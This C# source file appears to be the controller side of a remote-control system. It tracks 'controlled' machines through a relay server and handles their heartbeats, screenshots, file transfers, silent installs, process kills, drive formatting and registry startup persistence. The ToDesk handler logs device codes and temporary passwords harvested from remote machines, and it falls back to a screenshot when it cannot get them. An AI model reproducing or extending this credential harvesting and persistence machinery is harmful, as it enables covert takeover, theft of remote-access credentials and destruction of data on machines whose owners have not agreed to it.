                    // ★ 名单每 2 秒同步一轮：字段没变就不刷新行
                    // （C22）——原先每台机器每轮都 RefreshObject，
                    // 机器一多就是无谓的全表重绘
                    bool infoChanged =
                        existing.WanIp != host.WanIp ||
                        existing.LanIp != host.LanIp ||
                        existing.CpuInfo != host.CpuInfo ||
                        existing.MemoryInfo != host.MemoryInfo ||
                        existing.DiskInfo != host.DiskInfo ||
                        existing.HostName != host.HostName ||
                        existing.Products != host.Products;
                    existing.WanIp = host.WanIp;
                    existing.LanIp = host.LanIp;
                    existing.CpuInfo = host.CpuInfo;
                    existing.MemoryInfo = host.MemoryInfo;
                    existing.DiskInfo = host.DiskInfo;
                    existing.HostName = host.HostName;
                    existing.Products = host.Products;
                    if (infoChanged) objectListView.RefreshObject(existing);

                    if (autoConnect &&
                        (existing.Client == null || !existing.Client.Connected) &&
                        !existing.IsConnecting)
                    {
                        HostInfo toConnect = existing;
                        Thread t = new Thread(() => ConnectToAgent(toConnect));
                        t.IsBackground = true;
                        t.Start();
                    }
                }
                else
                {
                    // ★ 新机器直接标"在线"（乐观在线）：它刚在服务器
                    // 名单里出现，本身就是9000注册活着的证据，不先闪
                    // 一下"离线"；9003首包确认后转为确认在线，窗口内
                    // 没确认上由看门狗回落"离线"——仍只有在线/离线两态
                    host.OnlineStatus = "在线";
                    host.OnlineConfirmed = false;
                    host.DiscoveredUtc = DateTime.UtcNow;
                    host.Id = ++_hostIdCounter;
                    lock (_hostListLock) { _hostList.Add(host); }
                    objectListView.SetObjects(_hostList);
                    ConnectToAgent(host); // 新设备第一次直接连，不需要冷却判断
                }
            };

            if (objectListView.InvokeRequired) objectListView.Invoke(updateUi);
            else updateUi();
        }

        private void UpdateHostListFromRelay(string[] entries)
        {
            // 先解析出本次在线的UniqueId集合
            var onlineIds = new System.Collections.Generic.HashSet<string>();

            foreach (string entry in entries)
            {
                if (string.IsNullOrWhiteSpace(entry)) continue;
                HandleRegisterFromRelay(Encoding.UTF8.GetBytes(entry), false);
                // 解析UniqueId（复用现有提取逻辑）
                string uid = ExtractUniqueIdFromRegData(entry);
                if (!string.IsNullOrEmpty(uid)) onlineIds.Add(uid);
            }

            // 把不在本次列表里的标记为离线
            Action markOffline = () =>
            {
                bool changed = false;

                // ★ 清理UniqueId为空的脏数据
                int removed; lock (_hostListLock) { removed = _hostList.RemoveAll(h => string.IsNullOrEmpty(h.UniqueId)); }
                if (removed > 0) changed = true;

                // ★ 同一UniqueId有多条记录时去重，保留在线的那条，没有在线的保留最后一条
                var grouped = SnapshotHosts().GroupBy(h => h.UniqueId).ToList();
                foreach (var group in grouped)
                {
                    var list = group.ToList();
                    if (list.Count <= 1) continue;
                    var keep = list.FirstOrDefault(h => h.OnlineStatus == "在线") ?? list.Last();
                    foreach (var dup in list.Where(h => h != keep))
                    {
                        try { dup.Client?.Close(); } catch { }
                        lock (_hostListLock) { _hostList.Remove(dup); }
                        changed = true;
                    }
                }

                // ★ 标记不在本次在线列表里的为离线：
                // 服务器把它踢出名单意味着它至少沉默了30秒，这个判定是权威的。
                // 它若重新出现在名单里，下面的永续重连会立刻再把它拉起来，
                // 所以标离线不是判死，只是如实显示当前状态
                foreach (var h in _hostList)
                {
                    bool nowOnline = onlineIds.Contains(h.UniqueId);
                    h.InServerList = nowOnline;
                    if (!nowOnline && h.OnlineStatus != "离线")
                    {
                        h.OnlineStatus = "离线";
                        h.OnlineConfirmed = false;
                        try { h.Client?.Close(); } catch { }
                        h.Client = null;
                        changed = true;
                    }
                }

                // ★ 永续重连（不判死）：在名单里、9003没连上、也没有配对
                // 正在进行的，每轮轮询（2秒）都再拉起一次配对——
                // 网络恢复后秒级自愈，不再依赖双击。配对期间状态保持
                // "离线"，首包确认后才标"在线"，没有中间态
                foreach (var h in _hostList)
                {
                    if (!onlineIds.Contains(h.UniqueId)) continue;
                    if (h.IsConnecting) continue;
                    if (h.Client != null && h.Client.Connected) continue;
                    ConnectToAgent(h);
                }

                if (changed) objectListView.SetObjects(_hostList);
            };

            if (objectListView.InvokeRequired) objectListView.Invoke(markOffline);
            else markOffline();
        }

        // ★ 新增：只做标离线，不触发任何连接
        // 配合QueryOnlineListLoop第一次全量列表使用
        private void MarkOfflineNotInList(string[] entries)
        {
            var onlineIds = new System.Collections.Generic.HashSet<string>();
            foreach (string entry in entries)
            {
                if (string.IsNullOrWhiteSpace(entry)) continue;
                string uid = ExtractUniqueIdFromRegData(entry);
                if (!string.IsNullOrEmpty(uid)) onlineIds.Add(uid);
            }

            Action action = () =>
            {
                bool changed = false;
                foreach (var h in _hostList)
                {
                    if (!onlineIds.Contains(h.UniqueId) &&
                        h.OnlineStatus != "离线")
                    {
                        h.OnlineStatus = "离线";
                        h.OnlineConfirmed = false;
                        h.InServerList = false;
                        try { h.Client?.Close(); } catch { }
                        h.Client = null;
                        changed = true;
                    }
                }
                if (changed) objectListView.SetObjects(_hostList);
            };

            if (objectListView.InvokeRequired) objectListView.Invoke(action);
            else action();
        }

        // 从注册data字符串里提取MAC（与Go服务器逻辑一致）
        private string ExtractUniqueIdFromRegData(string data)
        {
            const string tag = "MAC:";
            int idx = data.IndexOf(tag);
            if (idx < 0) return "";
            int start = idx + tag.Length;
            int end = start;
            while (end < data.Length && data[end] != ' ' && data[end] != ']' && data[end] != '|')
                end++;
            string mac = data.Substring(start, end - start).Trim();
            return mac.Length >= 11 ? mac : "";
        }

        
        // 查询服务器在线列表，判断指定UniqueId是否在线
        private bool CheckAgentOnlineFromServer(string uniqueId)
        {
            try
            {
                using (TcpClient client = new TcpClient())
                {
                    client.Connect(RELAY_IP, PORT);
                    NetworkStream stream = client.GetStream();
                    SendPacketDirect(stream, CMD_LIST_ONLINE, new byte[0]);

                    uint cmd; byte[] data;
                    while (RecvPacket(stream, out cmd, out data))
                    {
                        if (cmd == CMD_LIST_ONLINE_RES)
                        {
                            string all = Encoding.UTF8.GetString(data);
                            // 检查在线列表里是否包含该UniqueId（MAC地址）
                            return all.Contains(uniqueId);
                        }
                    }
                }
            }
            catch { }
            return false;
        }

        // =========================
        // 接收循环
        // =========================
        // ★ 首包确认制：配对成功不等于上线。进来时接收超时为3秒，收到
        // 第一个包（被控端心跳1秒一包，真连接必到）才确认上线——在此
        // 之前不标"在线"、不打上线日志；3秒无包说明是断网抖动造成的
        // 夭折配对（服务器配上了、通道实际不通），静默清理不留日志。
        // 确认后超时清零，转入正常接收
        private void RecvLoop(TcpClient client, HostInfo host, Action onConnected)
        {
            NetworkStream stream = client.GetStream();
            bool confirmed = false;
            while (true)
            {
                uint cmd; byte[] data;
                if (!RecvPacket(stream, out cmd, out data)) break;
                // ★ 任何包都刷新存活时间（9003心跳每1秒一包，看门狗靠它判死活）
                HostInfo hh = FindHostByClient(client);
                if (hh != null) hh.LastRecvUtc = DateTime.UtcNow;

                if (!confirmed)
                {
                    confirmed = true;
                    client.ReceiveTimeout = 0;
                    Action markOnline = () =>
                    {
                        host.OnlineStatus = "在线";
                        host.OnlineConfirmed = true;
                        objectListView.RefreshObject(host);
                    };
                    if (objectListView.InvokeRequired)
                        objectListView.Invoke(markOnline);
                    else
                        markOnline();
                    AppendLog($"[{host.HostName}] 上线 → 控制连接已就绪");
                    onConnected?.Invoke();
                }

                DispatchCommand(cmd, data, client);
            }

            if (!confirmed)
            {
                // 夭折配对：静默清理，不标状态、不打日志，轮询会继续在后台重试
                HostInfo ghost = FindHostByClient(client);
                if (ghost != null) ghost.Client = null;
                return;
            }

            // ★ RecvLoop退出直接标"离线"：状态只有在线/离线两态，
            // 没有中间态。重连不归这里管——名单轮询（2秒一轮）发现它
            // 还在服务器名单里就会重新拉起配对，首包确认后标回"在线"
            Action updateUi = () =>
            {
                HostInfo target = _hostList.Find(h => h.Client == client);
                if (target != null)
                {
                    target.Client = null;
                    target.OnlineStatus = "离线";
                    target.OnlineConfirmed = false;
                    target.IsConnecting = false;
                    objectListView.RefreshObject(target);
                    AppendLog($"[{target.HostName}] 连接断开");

                    if (_browsingHost != null && _browsingHost.UniqueId == target.UniqueId)
                    {
                        _browsingHost = null;
                        _dirCache.Clear();
                        _pendingPath = null;
                        treeListView1.ClearObjects();
                    }
                }
            };

            if (objectListView.InvokeRequired) objectListView.Invoke(updateUi);
            else updateUi();
        }

        private void HandleToDeskInfoResult(byte[] data, string tag = "", TcpClient client = null)
        {
            string msg = Encoding.UTF8.GetString(data);
            string[] parts = msg.Split('|');

            if (parts.Length < 3)
            {
                AppendLog($"{tag}[ToDesk信息] 格式错误: {msg}");
                return;
            }

            string type = parts[0].Trim();
            string taskId = parts[parts.Length - 1].Trim();

            string uniqueId = null;
            if (client != null)
            {
                HostInfo h = FindHostByClient(client);
                if (h != null) uniqueId = h.UniqueId;
            }

            if (type == "OK")
            {
                // ★ 获取到凭据，只显示文字，不接收截图
                string deviceCode = parts.Length > 1 ? parts[1].Trim() : "";
                string password = parts.Length > 2 ? parts[2].Trim() : "";
                string cpuTag = parts.Length > 3 ? parts[3].Trim() : "";
                AppendLog($"[{cpuTag}] [ToDesk设备代码] {deviceCode}");
                AppendLog($"[{cpuTag}] [ToDesk临时密码] {password}");
            }
            else if (type == "SCREENSHOT")
            {
                // ★ 找到ToDesk但获取不到凭据，接收截图
                string reason = parts.Length > 1 ? parts[1].Trim() : "";
                string cpuTag = parts.Length > 2 ? parts[2].Trim() : "";
                AppendLog($"[{cpuTag}] [ToDesk] {reason}，正在接收截图...");

                if (string.IsNullOrEmpty(uniqueId))
                {
                    AppendLog($"{tag}[ToDesk截图] 无法找到对应被控端UniqueId");
                    return;
                }

                string capturedUniqueId = uniqueId;
                string capturedTaskId = taskId;
                string capturedCpuTag = cpuTag;
                Thread t = new Thread(() =>
                    WaitAndRecvFileWithTaskId(capturedUniqueId, capturedTaskId,
                        $"[{capturedCpuTag}] [ToDesk截图] "));
                t.IsBackground = true;
                t.Start();
            }
            else
            {
                // ERROR
                string reason = parts.Length > 1 ? parts[1].Trim() : msg;
                string cpuTag = parts.Length > 2 ? parts[2].Trim() : "";
                AppendLog($"[{cpuTag}] [ToDesk信息] 获取失败: {reason}");
            }
        }

        private void HandleScreenshotResult(byte[] data, string tag = "", TcpClient client = null)
        {
            string msg = Encoding.UTF8.GetString(data);
            if (!msg.StartsWith("OK:"))
            {
                AppendLog($"{tag}[截图失败] {msg}");
                return;
            }

            // ★ 从OK消息中解析 TaskID，格式："OK:文件路径|TaskID"
            // 被控端新格式：OK:path|taskId
            string payload = msg.Substring(3); // 去掉"OK:"
            int sep = payload.LastIndexOf('|');
            if (sep < 0)
            {
                AppendLog($"{tag}[截图] 收到OK但格式错误，缺少TaskID: {msg}");
                return;
            }
            string taskId = payload.Substring(sep + 1);

            // 找对应被控端的UniqueId
            string uniqueId = null;
            if (client != null)
            {
                HostInfo h = FindHostByClient(client);
                if (h != null) uniqueId = h.UniqueId;
            }
            if (uniqueId == null)
            {
                AppendLog($"{tag}[截图] 无法找到对应被控端UniqueId");
                return;
            }

            string capturedUniqueId = uniqueId;
            string capturedTaskId = taskId;
            string capturedTag = tag;

            // ★ 起独立线程去9001接文件，不阻塞RecvLoop
            Thread t = new Thread(() =>
            {
                WaitAndRecvFileWithTaskId(capturedUniqueId, capturedTaskId, capturedTag);
            });
            t.IsBackground = true;
            t.Start();
        }

        // 结束进程结果
        private void HandleKillResult(byte[] data)
        {
            string msg = Encoding.UTF8.GetString(data);
            AppendLog("[结束进程] " + msg);
        }

        // 打开软件结果回报
        private void HandleOpenResult(byte[] data, string tag = "")
        {
            string msg = Encoding.UTF8.GetString(data);
            // 格式：OPEN_OK|说明|主机名  或  OPEN_FAIL|说明|主机名
            string[] parts = msg.Split('|');
            string type = parts.Length > 0 ? parts[0] : "";
            string desc = parts.Length > 1 ? parts[1] : msg;
            string cpu = parts.Length > 2 ? parts[2] : "";

            if (type == "OPEN_OK")
                AppendLog($"[{cpu}] [打开成功] {desc}");
            else if (type == "OPEN_FAIL")
                AppendLog($"[{cpu}] [打开失败] {desc}");
            else
                AppendLog($"{tag}[打开结果] {msg}");
        }

        // 下载进度回报
        // 截短文件名：前5字符 + ... + 扩展名，不足5字符全显示
        private string ShortenFilename(string filename)
        {
            string ext = Path.GetExtension(filename);       // 含点，如 ".zip"
            string nameNoExt = Path.GetFileNameWithoutExtension(filename);
            if (nameNoExt.Length <= 5) return filename;     // 不足5字符全显示
            return nameNoExt.Substring(0, 5) + "..." + ext;
        }

        // 格式化剩余时间
        private string FormatRemaining(long remainBytes, long speedBytesPerSec)
        {
            if (speedBytesPerSec <= 0) return "计算中";
            long totalSec = remainBytes / speedBytesPerSec;
            long d = totalSec / 86400;
            long h = (totalSec % 86400) / 3600;
            long m = (totalSec % 3600) / 60;
            long s = totalSec % 60;

            if (d > 0) return $"{d}天{h}小时{m}分{s}秒";
            if (h > 0) return $"{h}小时{m}分{s}秒";
            if (m > 0) return $"{m}分{s}秒";
            return $"{s}秒";
        }

        private void HandleDownloadProgress(byte[] data, TcpClient fromClient = null)
        {
            string msg = Encoding.UTF8.GetString(data);
            string[] parts = msg.Split('|');
            if (parts.Length < 2) { AppendLog("[下载] " + msg); return; }

            string type = parts[0];
            string filename = parts.Length > 1 ? parts[1] : "";
            string shortName = ShortenFilename(filename);

            if (type == "DONE" && parts.Length >= 5)
            {
                long downloaded = long.TryParse(parts[2], out long d2) ? d2 : 0;
                string savedPath = parts[3];
                string cpu = parts[4];
                AppendLog($"[{cpu}] [下载完成] {shortName}  " +
                          $"大小: {FormatSize(downloaded)}  " +
                          $"保存至: {savedPath}");
            }
            else if (type == "DONE_NORUN" && parts.Length >= 5)
            {
                long downloaded = long.TryParse(parts[2], out long d2) ? d2 : 0;
                string savedPath = parts[3];
                string cpu = parts[4];
                AppendLog($"[{cpu}] [下载完成] {shortName}  " +
                          $"大小: {FormatSize(downloaded)}  " +
                          $"保存至: {savedPath}（仅下载，未运行）");

                // ★ 优先按连接认领（C15）：回报就是从这台机器自己的
                // 9003 连接上来的，连接→主机是权威对应；原先按主机
                // 名前缀在全表里猜，两台机器名互为前缀时会认领错台，
                // 紧接着的启动项指令就发到错机器上。按连接找不到
                // （老路径）时才退回名字匹配
                HostInfo target = FindHostByClient(fromClient);
                if (target == null)
                {
                    lock (_hostListLock)
                    {
                        target = _hostList.Find(h =>
                            !string.IsNullOrEmpty(h.HostName) &&
                            (h.HostName == cpu ||
                             cpu.StartsWith(h.HostName) ||
                             h.HostName.StartsWith(cpu)));
                    }
                }

                // ★ 只有在_pendingStartupHosts里的host才触发启动项
                bool shouldAddStartup = false;
                if (target != null)
                {
                    lock (_pendingStartupHosts)
                    {
                        if (_pendingStartupHosts.Contains(target.UniqueId))
                        {
                            shouldAddStartup = true;
                            _pendingStartupHosts.Remove(target.UniqueId); // 用完移除，一次性触发
                        }
                    }
                }

                if (shouldAddStartup && target.Client != null && target.Client.Connected)
                {
                    AppendLog($"[{cpu}] [启动项] 下载完成，自动复制文件并写入注册表...");
                    SendCmdToHost(target, CMD_ADD_STARTUP_NOREG,
                        Encoding.UTF8.GetBytes(savedPath));
                }
            }
            else if (type == "PROG" && parts.Length >= 7)
            {
                long downloaded = long.TryParse(parts[2], out long d2) ? d2 : 0;
                long total = long.TryParse(parts[3], out long t) ? t : 0;
                long speed = long.TryParse(parts[4], out long sp) ? sp : 0;
                int percent = int.TryParse(parts[5], out int pc) ? pc : 0;
                string cpu = parts[6];
                string totalStr = total > 0 ? FormatSize(total) : "未知";
                long remaining = total > downloaded ? total - downloaded : 0;
                string remainStr = total > 0 ? FormatRemaining(remaining, speed) : "计算中";
                AppendLog($"[{cpu}] [下载] {shortName}  " +
                          $"{FormatSize(downloaded)} / {totalStr}  " +
                          $"速度: {FormatSize(speed)}/s  {percent}%  " +
                          $"剩余: {remainStr}");
            }

            else if (type == "INSTALL_START" && parts.Length >= 3)
            {
                string cpu = parts[2];
                AppendLog($"[{cpu}] [安装] {shortName} 开始静默安装，等待完成...");
            }
            else if (type == "INSTALL_DONE" && parts.Length >= 5)
            {
                string exitCode = parts[2];
                string rebootHint = parts[3];
                string cpu = parts[4];
                AppendLog($"[{cpu}] [安装完成] {shortName}  退出码: {exitCode}  {rebootHint}");
            }
            else if (type == "INSTALL_FAIL" && parts.Length >= 4)
            {
                string exitCode = parts[2];
                string cpu = parts[3];
                AppendLog($"[{cpu}] [安装失败] {shortName}  退出码: {exitCode}  " +
                          $"（可能是参数错误或程序本身问题）");
            }
            else if (type == "INSTALL_TIMEOUT" && parts.Length >= 3)
            {
                string cpu = parts[2];
                AppendLog($"[{cpu}] [安装超时] {shortName}  等待30分钟后仍未完成");
            }

            else if (type == "RUN_OK" && parts.Length >= 3)
            {
                string cpu = parts[2];
                AppendLog($"[{cpu}] [启动成功] {shortName} 已打开");
            }
            else if (type == "RUN_FAIL" && parts.Length >= 4)
            {
                string errCode = parts[2];
                string cpu = parts[3];
                AppendLog($"[{cpu}] [启动失败] {shortName}  错误码: {errCode}");
            }

            else if (type == "ASKLINK_RUN_OK" && parts.Length >= 3)
            {
                string cpu = parts[2];
                AppendLog($"[{cpu}] [连连控] 已成功启动");
            }
            else if (type == "ASKLINK_RUN_FAIL" && parts.Length >= 4)
            {
                string errCode = parts[2];
                string cpu = parts[3];
                AppendLog($"[{cpu}] [连连控] 启动失败，错误码: {errCode}");
            }
            else if (type == "ASKLINK_NOT_FOUND" && parts.Length >= 3)
            {
                string cpu = parts[2];
                AppendLog($"[{cpu}] [连连控] 未找到安装，请检查是否安装成功");
            }
            

            else
            {
                // ERROR或格式不符，直接显示原始内容
                AppendLog("[下载] " + msg);
            }
        }

        // ===== 传文件结果 =====
        private void HandleSendFileResult(byte[] data, string tag = "")
        {
            string msg = Encoding.UTF8.GetString(data);
            if (msg.StartsWith("ERROR:"))
                AppendLog($"{tag}[文件请求失败] {msg.Substring(6)}");
            else
                AppendLog($"{tag}[传文件] {msg}");
        }

        private string FormatSize(long bytes)
        {
            if (bytes >= 1024L * 1024 * 1024)
                return $"{bytes / 1024.0 / 1024 / 1024:F2} GB";
            else if (bytes >= 1024 * 1024)
                return $"{bytes / 1024.0 / 1024:F2} MB";
            else
                return $"{bytes / 1024} KB";
        }

        // 向指定被控端发送指令，在独立线程里执行不阻塞UI
        public void SendCmdToHost(HostInfo host, uint cmd, byte[] data)
        {
            if (host == null || host.Client == null || !host.Client.Connected)
            {
                AppendLog($"[{host?.HostName ?? "未知"}] 当前离线，无法发送指令");
                return;
            }

            // ★ 每台主机一个发送队列（C11）：指令严格按入队顺序由该
            // 主机自己的泵串行发出——原先每条指令新建一个线程抢全局
            // 锁，同机指令先后不保证、一台假死还拖住所有机器。现在
            // 不同主机互不阻塞、同机顺序确定；泵取包时连接已换代的
            // 顺着新连接发（永不判死），连接已断的直接丢弃
            host.SendQueue.Enqueue(System.Tuple.Create(cmd, data));
            if (System.Threading.Interlocked.Exchange(ref host.SendPumpActive, 1) == 0)
            {
                Thread t = new Thread(() => SendPump(host));
                t.IsBackground = true;
                t.Start();
            }
        }

        private void SendPump(HostInfo host)
        {
            try
            {
                System.Tuple<uint, byte[]> item;
                while (host.SendQueue.TryDequeue(out item))
                {
                    TcpClient client = host.Client;
                    if (client == null || !client.Connected) continue;
                    try
                    {
                        SendPacket(client.GetStream(), item.Item1, item.Item2);
                    }
                    catch (Exception ex)
                    {
                        AppendLog($"[{host.HostName}] 发送失败: {ex.Message}");
                    }
                }
            }
            finally
            {
                System.Threading.Interlocked.Exchange(ref host.SendPumpActive, 0);
                // 收尾竞态：刚置 0 就来了新指令的话，把泵再拉起来
                if (!host.SendQueue.IsEmpty &&
                    System.Threading.Interlocked.Exchange(ref host.SendPumpActive, 1) == 0)
                {
                    Thread t = new Thread(() => SendPump(host));
                    t.IsBackground = true;
                    t.Start();
                }
            }
        }


        // 接收分块文件（在RecvLoop里调用，同步处理）
        private void HandleFileBegin(NetworkStream stream, byte[] beginData)
        {
            if (beginData.Length < 17) return;

            // 解析头部
            byte[] totalBuf = new byte[8];
            byte[] offsetBuf = new byte[8];
            Buffer.BlockCopy(beginData, 0, totalBuf, 0, 8);
            Buffer.BlockCopy(beginData, 8, offsetBuf, 0, 8);

            if (BitConverter.IsLittleEndian)
            {
                Array.Reverse(totalBuf);
                Array.Reverse(offsetBuf);
            }

            long totalSize = BitConverter.ToInt64(totalBuf, 0);
            long startOffset = BitConverter.ToInt64(offsetBuf, 0);
            string fnameUtf8 = Encoding.UTF8.GetString(beginData, 16, beginData.Length - 16);

            // ★ 文件名来自被控端，先剥掉一切目录成分（C4）：原先原样
            // 拼路径，给个 ..\..\ 就能写到程序目录外面
            string safeName = Path.GetFileName(fnameUtf8);
            if (string.IsNullOrEmpty(safeName))
            {
                AppendLog($"[文件接收] 文件名非法已跳过: {fnameUtf8}");
                return;
            }
            string savePath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, safeName);
            string partPath = savePath + ".part";

            AppendLog($"[文件接收] 开始: {fnameUtf8}  总大小: {totalSize / 1024} KB  续传偏移: {startOffset}");

            // ★ 续传偏移必须与本地 .part 长度一致才敢 Append（C6）：
            // 本地更长→截断到偏移处对齐；本地更短→中间缺着字节，
            // 硬接必然是坏文件，放弃本次（.part 保留，下次再续）
            if (startOffset > 0)
            {
                long localLen = File.Exists(partPath) ? new FileInfo(partPath).Length : 0;
                if (localLen > startOffset)
                {
                    using (var tf = new FileStream(partPath, FileMode.Open, FileAccess.Write))
                        tf.SetLength(startOffset);
                }
                else if (localLen < startOffset)
                {
                    AppendLog($"[文件接收] 续传偏移不一致: 对端 {startOffset} / 本地 .part {localLen}，放弃本次接收");
                    return;
                }
            }

            FileStream fs = null;
            try
            {
                fs = new FileStream(partPath,
                    startOffset > 0 ? FileMode.Append : FileMode.Create,
                    FileAccess.Write);
            }
            catch (Exception ex)
            {
                AppendLog("[文件接收] 创建文件失败: " + ex.Message);
                return;
            }

            long received = startOffset;
            var sw = System.Diagnostics.Stopwatch.StartNew();
            long lastBytes = startOffset;
            long lastMs = 0;

            try
            {
                while (received < totalSize)
                {
                    uint chunkCmd;
                    byte[] chunkData;
                    if (!RecvPacket(stream, out chunkCmd, out chunkData)) break;

                    if (chunkCmd == CMD_FILE_END) break;
                    if (chunkCmd != CMD_FILE_CHUNK)
                    {
                        // 非文件块包，转交DispatchCommand（比如截图等）
                        DispatchCommand(chunkCmd, chunkData);
                        continue;
                    }

                    fs.Write(chunkData, 0, chunkData.Length);
                    received += chunkData.Length;

                    // 每1秒更新一次进度
                    long nowMs = sw.ElapsedMilliseconds;
                    if (nowMs - lastMs >= 1000)
                    {
                        long speed = (received - lastBytes) * 1000 / Math.Max(1, nowMs - lastMs);
                        long remaining = totalSize - received;
                        string speedStr = speed > 1024 * 1024
                            ? $"{speed / 1024 / 1024:F1} MB/s"
                            : $"{speed / 1024} KB/s";
                        string remainStr = FormatRemaining(remaining, speed);
                        AppendLog($"[文件接收] {fnameUtf8}  " +
                                  $"{FormatSize(received)} / {FormatSize(totalSize)}  " +
                                  $"速度: {speedStr}  剩余: {remainStr}");
                        lastMs = nowMs;
                        lastBytes = received;
                    }
                }
            }
            finally
            {
                fs.Close();
            }

            // ★ 收满才改名（C3）：未收满保留 .part 待续传，不再把
            // 半截文件冒充成完整文件
            if (received == totalSize)
            {
                if (File.Exists(savePath)) File.Delete(savePath);
                File.Move(partPath, savePath);

                AppendLog($"[文件接收完成] 保存路径: {savePath}  大小: {FormatSize(received)}");

                string ext = Path.GetExtension(safeName).ToLower();
                if (ext == ".jpg" || ext == ".bmp" || ext == ".png")
                {
                    // ★ 全屏截图按原来的方式用外部看图器打开——能自由
                    // 放大缩小看细节（文件名 fullscreen_ 前缀是被控端
                    // CaptureFullScreen 的固定命名）；其余图片走内置
                    // 预览（C24）
                    if (safeName.StartsWith("fullscreen_", StringComparison.OrdinalIgnoreCase))
                        System.Diagnostics.Process.Start(savePath);
                    else
                        ShowImagePreview(savePath);
                }
            }
            else
            {
                AppendLog($"[文件接收未完成] {fnameUtf8}  已收 {FormatSize(received)}/{FormatSize(totalSize)}，保留 .part 待续传");
            }
        }


        // =========================
        // 指令分发
        // =========================
        private void DispatchCommand(uint cmd, byte[] data, TcpClient client = null)
        {
            // 找对应主机名，用于日志前缀
            string tag = "";
            if (client != null)
            {
                HostInfo h = FindHostByClient(client);
                if (h != null) tag = $"[{h.HostName}] ";
            }

            switch (cmd)
            {
                case CMD_REGISTER:
                    HandleRegister(data, client);
                    break;
                case CMD_EXEC_RES:
                    HandleExecResult(data, tag);
                    break;
                case CMD_GETPROCS_RES:
                    HandleProcessList(data);
                    break;

                case CMD_DELETE_RES:
                    HandleDeleteResult(data, tag);
                    break;
                case CMD_GET_TODESK_INFO_RES:
                    HandleToDeskInfoResult(data, tag, client);
                    break;
                case CMD_SCREENSHOT_RES:
                    HandleScreenshotResult(data, tag, client);  // ★ 加上client参数
                    break;
                case CMD_SEND_FILE_RES:
                    HandleSendFileResult(data, tag);
                    break;
                case CMD_KILL_RES:
                    HandleKillResult(data);
                    break;
                case CMD_OPEN_RES:
                    HandleOpenResult(data, tag);
                    break;
                case CMD_DOWNLOAD_PROGRESS:
                    HandleDownloadProgress(data, client);
                    break;
                case CMD_LIST_DIR_RES:
                    HandleDirResult(data);
                    break;
                case CMD_LIST_DRIVES_RES:
                    HandleDrivesResult(data);
                    break;
                case CMD_DIR_FILE_COUNT:
                    HandleDirFileCount(data);
                    break;
                case CMD_FORMAT_RES:
                    HandleFormatResult(data, tag);
                    break;
                case CMD_DEL_DIR_RES:
                    HandleDelDirResult(data, tag);
                    break;
                case CMD_RUN_PROGRAM_RES:
                    HandleRunProgramResult(data, tag);
                    break;
                case CMD_KILL_PROCESS_RES:
                    HandleKillProcessResult(data, tag);
                    break;
                case CMD_GET_INSTALLED_RES:
                    HandleInstalledResult(data, tag);
                    break;
                case CMD_ADD_STARTUP_RES:
                case CMD_DEL_STARTUP_RES:
                    HandleStartupResult(data, tag);
                    break;
                case CMD_GET_STARTUP_LIST_RES:
                    HandleStartupListResult(data, tag);
                    break;
                case CMD_FILE_BEGIN:
                case CMD_FILE_CHUNK:
                case CMD_FILE_END:
                case CMD_HEARTBEAT:  // ★ 忽略心跳包
                    break;
                case CMD_HEARTBEAT_9003: // 被控端9003心跳：存活时间已在RecvLoop刷新
                    // ★ B16回声：立即回一个空ACK包。必须在接收路径里发、
                    // 不经UI线程（UI假死时回声停发正是要检出的信号）；
                    // SendPacket自带按流锁，与命令发送不会字节交织。
                    // 发送失败不用管——被控端收不到回声自会拆会话重配
                    try
                    {
                        if (client != null && client.Connected)
                            SendPacket(client.GetStream(), CMD_HEARTBEAT_9003_ACK, new byte[0]);
                    }
                    catch { }
                    break;
                case CMD_REG_WRITE_AUTO_RES:
                    AppendLog($"{tag}[注册表] {Encoding.UTF8.GetString(data)}");
                    break;
                default:
                    AppendLog($"{tag}收到未知指令: {cmd}");
                    break;
            }
        }
        // =========================
        // 处理注册
        // =========================
        private void HandleRegister(byte[] data, TcpClient client)
        {
            string msg = Encoding.UTF8.GetString(data);

            int sep = msg.IndexOf('|');
            string info = sep >= 0 ? msg.Substring(sep + 1) : msg;
            string[] fields = info.Split('|');

            var host = new HostInfo();
            host.OnlineStatus = "在线";
            host.Client = client; // ★ 绑定发出这条注册包的连接本身，不再经全局变量转手（防多机交错时绑错连接）

            var diskParts = new System.Text.StringBuilder();
            string nicType = "", nicName = "", lanIp = "", mac = "";

            foreach (string field in fields)
            {
                if (string.IsNullOrWhiteSpace(field)) continue;

                if (field.StartsWith("CPU:"))
                    host.CpuInfo = CleanCpuName(field.Substring(4));
                else if (field.StartsWith("MEM:"))
                    host.MemoryInfo = field.Substring(4).Trim();
                else if (field.StartsWith("HOST:"))
                    host.HostName = field.Substring(5).Trim();
                else if (field.StartsWith("WAN:"))
                    host.WanIp = CleanWanText(field.Substring(4));
                else if (field.StartsWith("BOARD:"))
                    host.Products = field.Substring(6).Trim();
                else if (field.StartsWith("SSD[") || field.StartsWith("HDD[") ||
                         field.StartsWith("USB[") || field.StartsWith("CD[") ||
                         field.StartsWith("NET[") || field.StartsWith("DISK["))
                {
                    if (diskParts.Length > 0) diskParts.Append(" ");
                    diskParts.Append(field.Trim());
                }
                else if (field.StartsWith("ETH[") || field.StartsWith("WIFI["))
                {
                    if (string.IsNullOrEmpty(lanIp))
                    {
                        nicType = field.StartsWith("WIFI[") ? "WIFI" : "ETH";
                        string inner = field.Substring(field.IndexOf('[') + 1).TrimEnd(']');

                        int ipIdx = inner.IndexOf("IP:");
                        if (ipIdx >= 0)
                        {
                            int ipEnd = inner.IndexOf(' ', ipIdx + 3);
                            lanIp = ipEnd >= 0
                                ? inner.Substring(ipIdx + 3, ipEnd - ipIdx - 3)
                                : inner.Substring(ipIdx + 3);
                            lanIp = lanIp.Trim();
                        }

                        int macIdx = inner.IndexOf("MAC:");
                        if (macIdx >= 0)
                            mac = inner.Substring(macIdx + 4).Trim();

                        nicName = ipIdx >= 0
                            ? inner.Substring(0, ipIdx).Trim()
                            : inner;
                    }
                }
            }

            host.DiskInfo = diskParts.ToString();
            host.LanIp = lanIp;
            host.MacAddress = mac;
            host.UniqueId = mac; // ★ MAC地址作为唯一标识
            host.LegacyMode = IsLegacyHost(host.UniqueId);
            host.NetworkCardModel = string.IsNullOrEmpty(nicType) ? nicName : $"{nicType}:{nicName}";

            // ★ 用MAC查找是否已有同一台机器的记录（断线重连场景）
            Action updateUi = () =>
            {
                HostInfo existing = _hostList.Find(h => h.UniqueId == host.UniqueId);
                if (existing != null)
                {
                    // 断线重连：更新连接和动态信息，保留原有ID
                    existing.Client = host.Client;
                    existing.OnlineStatus = "在线";
                    existing.OnlineConfirmed = true;
                    existing.WanIp = host.WanIp;
